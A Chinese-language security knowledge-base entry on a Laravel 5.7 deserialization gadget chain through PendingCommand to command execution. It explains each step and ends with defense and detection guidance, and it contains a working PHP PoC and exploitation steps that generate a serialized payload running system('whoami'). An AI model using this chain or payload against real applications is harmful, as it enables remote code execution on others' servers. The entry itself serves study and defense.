---
id: web-php-deserialization-laravel57-pendingcommand-application-boundmethod-system-rce
title: Laravel 5.7 PendingCommand POP 链：__destruct→run→app[Kernel]->call 经 Container resolve 与 BoundMethod.call 落到 call_user_func_array(system)
type: scenario
domain: web
path: web/php/deserialization
technique: laravel57-pendingcommand-application-boundmethod-call-user-func
aliases:
- Laravel 5.7 反序列化 RCE
- PendingCommand POP 链
- Illuminate\Foundation\Testing\PendingCommand
- BoundMethod call_user_func_array system
- Laravel5.7 unserialize gadget
- bindings instances Application 属性污染
tags:
- php
- laravel
- deserialization
- pop-chain
- destruct
- container
- boundmethod
- call-user-func
- system
- rce
cve: []
severity: high
confidence: high
status: draft
affected_versions: Laravel 5.7（原文标注；PHP 7.3.5 环境）
created: '2026-11-16'
updated: '2026-11-16'
---

## 一句话结论

Laravel 5.7 自带的 `Illuminate\Foundation\Testing\PendingCommand` 可作反序列化入口：`__destruct()` 在 `hasExecuted` 为假时调用 `run()`，其中 `$this->app[Kernel::class]->call($this->command, $this->parameters)` 的 `app`、`command`、`parameters` 全部可由序列化串控制；把 app 设为 `Illuminate\Foundation\Application`，通过可控的 `bindings[Kernel]['concrete']` 或 `instances[Kernel]` 让 `app[Kernel::class]` 返回带 `call` 的容器对象后，`Container::call → BoundMethod::call → call_user_func_array($callback, $parameters)` 直接执行 `system('whoami')` 类命令。

## 原理

- **入口 `__destruct`**：`PendingCommand::__destruct()` 逻辑为 `if ($this->hasExecuted) { return; } $this->run();`，`hasExecuted` 默认 false；反序列化不执行构造器，所有 protected 属性直接来自序列化串，因此对象析构必然进入 `run()`。
- **通过 `mockConsoleOutput()`**：`run()` 先执行 `mockConsoleOutput()`，其中用 `Mockery::mock(OutputStyle::class.'[askQuestion]', [new ArrayInput($this->parameters), $this->createABufferedOutputMock()])`，并在 `foreach ($this->test->expectedQuestions ...)`、`createABufferedOutputMock()` 的 `foreach ($this->test->expectedOutput ...)` 中读取 `$this->test`。`test` 可控：用 `Faker\DefaultGenerator` 的 `__get()`（返回 `$this->default`）或 `Illuminate\Auth\GenericUser::__get()`（返回 `$this->attributes[$key]`）让它返回数组即可通过 foreach；`parameters` 必须是数组，否则 `ArrayInput` 构造报错。
- **触发 sink 行**：`$exitCode = $this->app[Kernel::class]->call($this->command, $this->parameters);`。`Kernel::class` 是固定值 `Illuminate\Contracts\Console\Kernel`；`$this->app` 可控为 `Illuminate\Foundation\Application`（继承 `Illuminate\Container\Container`、实现 ArrayAccess），于是 `$app[Kernel::class]` 走 `offsetGet($key) → make($key)`。
- **Container::make / resolve**：`make()` 转 `resolve($abstract, $parameters)`。`resolve()` 中 `$concrete = $this->getConcrete($abstract)`；无 contextual 绑定时 `getConcrete()` 返回 `$this->bindings[$abstract]['concrete']`。把 `bindings['Illuminate\Contracts\Console\Kernel']['concrete']` 设为任意可实例化类（如 `Illuminate\Foundation\Application`）后：`isBuildable($concrete, $abstract)` 为假（两者不等且非闭包），再 `make($concrete)` 递归一次；第二次解析时 `$concrete === $abstract`，`isBuildable` 为真，进入 `build($concrete)`，用 `ReflectionClass` 实例化该类并返回。若类不可实例化（接口/抽象类/私有构造），`isInstantiable()` 为假会抛 `BindingResolutionException`。
- **更短的 `instances` 分支**：`resolve()` 开头 `if (isset($this->instances[$abstract]) && ! $needsContextualBuild) { return $this->instances[$abstract]; }`。直接设置 `instances['Illuminate\Contracts\Console\Kernel']` 为预先构造的 `Application` 对象，可跳过 bindings/反射，一步返回带 `call` 的对象。
- **从 call 到命令执行**：`Application` 本身没有 `call`，落到父类 `Container::call($callback, array $parameters = [], $defaultMethod = null)` → `BoundMethod::call($this, $callback, $parameters, $defaultMethod)`。`isCallableWithAtSign('system')` 为假且 `defaultMethod` 为 null，走 `callBoundMethod($container, 'system', closure)`；`callBoundMethod` 判断 `! is_array($callback)` 成立，直接返回 `$default instanceof Closure ? $default() : $default`，即执行闭包内的 `call_user_func_array($callback, static::getMethodDependencies($container, $callback, $parameters))`。`getMethodDependencies` 对系统函数（无反射参数）返回 `array_merge([], $parameters)`，于是等价于 `call_user_func_array('system', ['whoami'])`，命令执行。
- **为什么成立**：容器的两项正常能力——「抽象名按属性绑定/实例缓存解析」和「call 任意 callable」——在反序列化可任意写 protected 属性时叠加成通用调用原语；`PendingCommand` 提供了 `__destruct → run() → app[Kernel]->call(...)` 这条触发壳。

## 触发条件

- 目标为 Laravel 5.7（laravel/framework 自带 `Illuminate\Foundation\Testing\PendingCommand`），且业务存在攻击者可控的 `unserialize()` 入口；
- vendor 中可自动加载 `PendingCommand`、`Illuminate\Foundation\Application`、`Faker\DefaultGenerator`（或 `Illuminate\Auth\GenericUser`）；
- mockery 可加载（`mockConsoleOutput()` 内 `Mockery::mock`；生产 `composer install --no-dev` 时缺失会中断该链）；
- PHP 版本满足 Laravel 5.7 要求（原文 PHP 7.3.5）。

## 利用步骤

1. 确认 Laravel 5.7 且存在可控 unserialize 入口（演示控制器 `unserialize($_GET['c'])`）。
2. 构造对象图：`PendingCommand`（`hasExecuted=false`、`command=system`、`parameters=['whoami']`、`test=DefaultGenerator(数组)`、`app=Application`）；`Application` 内设置 `instances['Illuminate\Contracts\Console\Kernel'] = 另一次 Application 实例`（POC2），或设置 `bindings['Illuminate\Contracts\Console\Kernel'] = ['concrete' => 'Illuminate\Foundation\Application']`（POC1）。
3. 用 PHP `serialize()` 生成序列化串并 URL 编码，提交到入口；对象析构时触发链，响应中可见命令输出。

## PoC

```php
<?php
namespace Illuminate\Foundation\Testing {
    class PendingCommand {
        protected $command; protected $parameters; public $test; protected $app;
        public function __construct($test, $app, $command, $parameters) {
            $this->app = $app; $this->test = $test;
            $this->command = $command; $this->parameters = $parameters;
        }
    }
}
namespace Faker {
    class DefaultGenerator {
        protected $default;
        public function __construct($default = null) { $this->default = $default; }
    }
}
namespace Illuminate\Foundation {
    class Application {
        protected $instances = [];
        public function __construct($kernelInstance = null) {
            if ($kernelInstance !== null) {
                $this->instances['Illuminate\Contracts\Console\Kernel'] = $kernelInstance;
            }
        }
    }
}
namespace {
    $test = new Faker\DefaultGenerator(['T0WN' => '1']);   // __get 返回数组，供 foreach
    $kernel = new Illuminate\Foundation\Application();      // 带 call 的容器对象
    $app = new Illuminate\Foundation\Application($kernel);  // instances[Kernel] 命中直接返回
    $payload = new Illuminate\Foundation\Testing\PendingCommand($test, $app, 'system', ['whoami']);
    echo urlencode(serialize($payload));
}
```

```text
GET /index?c=<urlencode(serialize(payload))>  ->  页面回显 whoami 输出
```

POC1 变体：`Application::__construct($bindings)` 中设置 `$this->bindings['Illuminate\Contracts\Console\Kernel'] = ['concrete' => 'Illuminate\Foundation\Application']`，由 `Container::build()` 反射实例化后返回。

## 变体与关联

- `command` 可换成 `exec`/`passthru`/`shell_exec` 等；`parameters` 为其参数数组。
- `test` 可用 `Illuminate\Auth\GenericUser`（`__get` 返回 `$this->attributes[$key]`）替代 `Faker\DefaultGenerator`；关键是 `expectedOutput` 返回数组。
- 关联同框架不同版本链：Laravel 8.x `PendingCommand` 走 `Container::resolve` 的 `extenders` 回调（见 `web-php-deserialization-laravel8-pendingcommand-container-extenders-system-rce`）；Laravel 5.4 `PendingBroadcast`、5.1 `WindowsPipes`/`ValidGenerator` 等链。
- 本条链与 Laravel 8 链的入口类同名但属性图与 sink 不同（5.7 是 `BoundMethod::call → call_user_func_array`，8.x 是 `extenders` 回调），版本环境也不同。

## 检测与防御

- 禁止对用户输入 `unserialize()`；必须使用时用 `allowed_classes` 白名单，封禁 `Illuminate\Foundation\Testing\PendingCommand`、`Illuminate\Foundation\Application`、`Faker\DefaultGenerator`、`Illuminate\Auth\GenericUser` 等 gadget 类。
- 生产部署 `composer install --no-dev` 移除 mockery/phpunit，提高利用门槛，但不能替代入口修复。
- 审计：全局搜索 `unserialize(` 入口；关注容器 `bindings`/`instances` 是否可被外部写值。
- 检测：请求参数出现 `O:`、`\0*\0` 序列化特征与 `Illuminate\Foundation\Testing\PendingCommand`、`hasExecuted`、`instances`、`bindings` 关键字；日志出现 `Call to a member function call() on string`；Web 进程异常命令行。
